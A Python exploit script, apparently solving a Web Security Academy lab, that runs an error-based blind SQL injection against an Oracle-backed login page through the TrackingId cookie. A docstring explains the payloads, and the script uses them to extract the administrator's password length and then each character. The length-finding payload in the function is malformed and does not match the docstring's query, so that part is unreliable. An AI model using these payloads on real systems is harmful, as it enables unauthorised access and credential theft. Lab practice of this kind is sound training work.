"""
this is oracle databse task
This script performs a blind SQL injection attack to determine the password of the administrator user. It first determines the length of the password by incrementing a counter until it receives a response indicating a successful condition.
Query to get password length: "'||(SELECT CASE WHEN LENGTH(password)={length} THEN to_char(1/0) ELSE '' END FROM users WHERE username='administrator')||'" return Internal Server Error only if password length is {length}
Query to get password character: "'||(SELECT CASE WHEN (SUBSTR(password, {n}, 1) = '{c}') THEN TO_CHAR(1/0) ELSE '' END FROM users where username='administrator')||'" return Internal Server Error only if {n}th character of password is {c}
"""

import requests

def determine_password_length():
    length = 1
    while True:
        payload = f"||(SELECT CASE WHEN LENGTH(password)={length} THEN ' ELSE '' END FROM users WHERE username='administrator')||'"
        cookies = {'TrackingId': tracking_cookie + payload}
        response = session.get(url, cookies=cookies)
        if 'Internal Server Error' in response.text:
            print(f"Password length: {length}")
            return length
        length += 1

session = requests.session()
url = 'https://0a13005703ea9a7482cfa1c100880008.web-security-academy.net/login'
get_response = session.get(url)
tracking_cookie = get_response.cookies['TrackingId']
password_length = determine_password_length()
password = ''
for n in range(1, password_length + 1):
    letters = 'abcdefghijklmnopqrstuvwxyz0123456789'
    for c in letters:
        payload = f"'||(SELECT CASE WHEN (SUBSTR(password, {n}, 1) = '{c}') THEN TO_CHAR(1/0) ELSE '' END FROM users where username='administrator')||'"
        cookies = {'TrackingId': tracking_cookie + payload}
        response = session.get(url, cookies=cookies)
        if 'Internal Server Error' in response.text:
            print(f"Character {n}: {c}")
            password += c
            break
print(f"Password: {password}")


